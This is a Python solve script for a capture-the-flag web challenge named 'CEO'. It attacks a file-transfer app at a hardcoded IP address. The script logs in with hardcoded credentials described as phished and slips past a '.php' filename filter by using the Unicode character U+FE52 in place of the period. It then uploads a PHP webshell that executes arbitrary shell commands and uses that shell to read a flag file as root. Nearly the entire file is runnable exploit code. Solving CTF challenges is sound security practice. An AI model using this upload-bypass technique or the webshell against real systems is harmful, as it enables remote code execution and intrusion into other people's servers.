#!/usr/bin/env python3
"""
CNCC 2026 FinalRound — Web — "CEO" (500 pts, author: vipha)

Attack chain (BEAM file-transfer app, new instance):
  1. Log in with the phished CEO credentials (admin:BeamShare2026!).
  2. Bypass the naive ".php" filename filter by replacing the ASCII period
     with U+FE52 (SMALL FULL STOP). The app's `endswith(".php")` check rejects
     it, but FrankenPHP/Caddy still executes it as PHP.
  3. Hit the uploaded webshell as root and read /app/flag.txt.

Usage:
    python3 solve.py                          # default target
    python3 solve.py http://13.250.10.247:8204
"""

import sys
import re

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://13.250.10.247:8204"
USERNAME = "admin"
PASSWORD = "BeamShare2026!"

# U+FE52 SMALL FULL STOP — looks like '.' but is byte-different from ASCII '.'
SHELL_NAME = "zz_probe\uFE52php"


def main():
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})

    # 1. Authenticate
    r = s.post(
        f"{BASE}/login.php",
        data={"username": USERNAME, "password": PASSWORD},
        allow_redirects=False,
        timeout=20,
    )
    if r.status_code != 302:
        print(f"[!] Login failed (status {r.status_code}) — credentials changed?")
        print(r.text[:500])
        sys.exit(1)
    print(f"[+] Logged in as {USERNAME}")

    # 2. Upload webshell bypassing the filename filter
    payload = '<?php echo "RCE_MARKER\\n"; system($_GET["c"] ?? "id"); echo "\\nDONE\\n"; ?>'
    r = s.post(
        f"{BASE}/",
        data={"visibility": "public"},
        files={"file": (SHELL_NAME, payload, "application/octet-stream")},
        timeout=20,
    )
    if r.status_code != 200:
        print(f"[!] Upload failed (status {r.status_code})")
        sys.exit(1)
    print(f"[+] Webshell uploaded as /uploads/{SHELL_NAME}")

    # 3. Read the flag via the root webshell
    ws_url = f"{BASE}/uploads/{SHELL_NAME}"
    r = requests.get(ws_url, params={"c": "cat /app/flag.txt"}, timeout=20)
    m = re.search(r"MPTC\{[^}]+\}", r.text)
    if m:
        flag = m.group(0)
        print(f"[+] FLAG: {flag}")
    else:
        print("[!] Flag pattern not found. Raw output:")
        print(r.text)


if __name__ == "__main__":
    main()
